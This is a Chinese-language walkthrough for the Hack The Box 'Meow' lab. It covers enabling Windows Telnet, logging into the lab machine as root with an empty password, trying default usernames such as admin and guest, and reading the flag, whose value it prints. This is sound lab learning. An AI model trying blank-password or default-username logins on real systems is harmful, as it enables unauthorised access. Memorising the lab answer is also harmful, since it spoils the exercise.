# 使用Windows Telnet直接攻击HTB Meow

## 🎯 最简单直接的方法

不用Python代码，直接用Windows自带的Telnet客户端！

---

## 📋 步骤1: 启用Telnet客户端

### 方法A: 使用批处理文件（推荐）

1. **右键点击** `backend/enable_telnet.bat`
2. 选择 **"以管理员身份运行"**
3. 等待完成

### 方法B: 手动启用

1. 按 `Win + R`
2. 输入: `optionalfeatures`
3. 按回车
4. 在列表中找到 **"Telnet客户端"**
5. 勾选它
6. 点击"确定"
7. 等待安装完成

### 方法C: 使用PowerShell（管理员）

```powershell
Enable-WindowsOptionalFeature -Online -FeatureName TelnetClient
```

---

## 🚀 步骤2: 连接到HTB Meow

### 方法A: 使用批处理文件

双击运行: `backend/telnet_attack.bat`

### 方法B: 手动命令

打开CMD或PowerShell，输入:

```cmd
telnet 10.129.98.72 23
```

---

## 🔐 步骤3: 登录

连接成功后，你会看到登录提示：

```
login:
```

**输入**:
```
root
```

然后会提示输入密码：

```
Password:
```

**直接按回车**（空密码）

---

## 🎉 步骤4: 获取Flag

登录成功后，你会看到shell提示符：

```
root@meow:~#
```

**执行命令**:

```bash
cat flag.txt
```

或者:

```bash
cat /root/flag.txt
```

**Flag会显示出来！** 🎉

---

## 📝 完整操作流程

```cmd
# 1. 启用Telnet（以管理员身份运行）
右键 enable_telnet.bat -> 以管理员身份运行

# 2. 连接
telnet 10.129.98.72 23

# 3. 登录
login: root
Password: (直接按回车)

# 4. 获取flag
root@meow:~# cat flag.txt

# 5. 退出
root@meow:~# exit
```

---

## 🔧 故障排除

### 问题1: "telnet不是内部或外部命令"

**原因**: Telnet客户端未启用

**解决**: 按照步骤1启用Telnet客户端

### 问题2: 连接超时或无响应

**可能原因**:
1. Clash VPN干扰
2. HTB机器未启动
3. OpenVPN未连接

**解决方法**:

**A. 临时关闭Clash（最快）**:
1. 右键Clash托盘图标
2. 点击"退出"
3. 重新尝试telnet连接
4. 完成后可以重启Clash

**B. 检查OpenVPN**:
```cmd
tasklist | findstr openvpn
```
应该看到openvpn.exe进程

**C. 检查HTB机器**:
- 访问 https://app.hackthebox.com
- 确认Meow机器状态是"Active"

### 问题3: 登录失败

**尝试其他用户名**:
- `admin`
- `meow`
- `user`
- `guest`

都用空密码（直接按回车）

---

## 💡 为什么直接用Telnet更好？

1. **不依赖Python代码** - 排除代码问题
2. **Windows原生支持** - 更稳定
3. **交互式操作** - 可以实时看到响应
4. **简单直接** - 不需要复杂配置

---

## 🎓 Telnet命令参考

### 连接

```cmd
telnet <IP> <端口>
telnet 10.129.98.72 23
```

### 退出Telnet

在Telnet会话中:
```
exit
```

或者按 `Ctrl + ]` 然后输入 `quit`

### 常用Linux命令

登录后可以执行:

```bash
whoami          # 查看当前用户
pwd             # 查看当前目录
ls              # 列出文件
ls -la          # 详细列出文件
cat flag.txt    # 查看flag文件
find / -name "flag.txt" 2>/dev/null  # 查找flag文件
```

---

## ✅ 预期结果

### 成功连接

```
Trying 10.129.98.72...
Connected to 10.129.98.72.
Escape character is '^]'.

  █  █         ▐▌     ▄█▄ █          ▄▄▄▄
  █▄▄█ ▀▀█ █▀▀ ▐▌▄▀    █  █▀█ █▀█    █▌▄█ ▄▀▀▄ ▀▄▀
  █  █ █▄█ █▄▄ ▐█▀▄    █  █ █ █▄▄    █▌▄█ ▀▄▄▀ █▀█

Meow login:
```

### 成功登录

```
Meow login: root
Password: 

Welcome to Ubuntu 20.04.2 LTS (GNU/Linux 5.4.0-77-generic x86_64)

root@meow:~#
```

### 获取Flag

```
root@meow:~# cat flag.txt
b40abdfe23665f766f9c61ecba8a4c19
```

---

## 🚀 快速开始

**最快的方法（3步）**:

1. **以管理员身份运行**: `backend/enable_telnet.bat`
2. **临时关闭Clash** (右键托盘图标 -> 退出)
3. **运行**: `backend/telnet_attack.bat`

然后按照提示登录即可！

---

## 📞 还有问题？

如果Telnet连接成功但无法接收数据，**100%是Clash干扰**。

**解决方案**: 临时关闭Clash（2分钟就够了）

---

**这是最简单、最直接、最可靠的方法！** 🎯
